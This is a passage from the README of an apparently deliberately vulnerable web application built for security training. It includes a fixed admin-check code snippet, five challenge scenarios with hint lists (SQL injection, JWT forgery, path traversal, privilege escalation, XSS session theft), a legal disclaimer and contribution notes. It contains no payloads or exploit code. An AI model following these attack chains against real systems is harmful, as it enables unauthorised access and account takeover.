                   db: Session = Depends(get_db)):
    user = get_current_user(authorization, db)
    if not user or not user.is_admin:
        raise HTTPException(403, "Admin access required")
    return user

@router.get("/users")
async def get_all_users(admin: User = Depends(get_admin_user),
                        db: Session = Depends(get_db)):
    return db.query(User).all()
```

---

## Challenge Scenarios

### Challenge 1: Database Takeover
**Objective:** Extract all user credentials and login as admin.
**Hints:**
1. Find the search functionality
2. Test for SQL injection
3. Extract the users table
4. Crack the password hashes

### Challenge 2: JWT Forgery
**Objective:** Create a valid admin token without knowing the password.
**Hints:**
1. Inspect the JavaScript files
2. Look for exposed secrets
3. Use the secret to forge a token
4. Access admin endpoints

### Challenge 3: Source Code Theft
**Objective:** Download the application's source code.
**Hints:**
1. Look for file download functionality
2. Try different paths
3. Read the authentication code
4. Find hardcoded secrets

### Challenge 4: Privilege Escalation Chain
**Objective:** Starting as an anonymous user, become an admin.
**Steps:**
1. Register a new account
2. Find the admin endpoints
3. Exploit broken access control
4. Elevate your privileges

### Challenge 5: XSS to Account Takeover
**Objective:** Steal an admin's session using XSS.
**Hints:**
1. Find where user input is displayed
2. Craft an XSS payload
3. Steal the JWT token
4. Use the stolen token

---

## Legal Disclaimer

This application is provided for **educational purposes only**.

By using this application, you agree to:

1. Only use it in isolated, controlled environments
2. Never deploy it to the public internet
3. Not use learned techniques against systems without explicit permission
4. Understand that unauthorized computer access is illegal

**The authors are not responsible for any misuse of this application.**

---

## Contributing

To add new vulnerabilities:

1. Create a new endpoint or modify existing ones
2. Document the vulnerability in this README
3. Add exploitation steps
4. Add remediation guide
5. Create a challenge scenario

---

## License

This project is for educational use only. Use responsibly.

---

*Happy (ethical) hacking!*
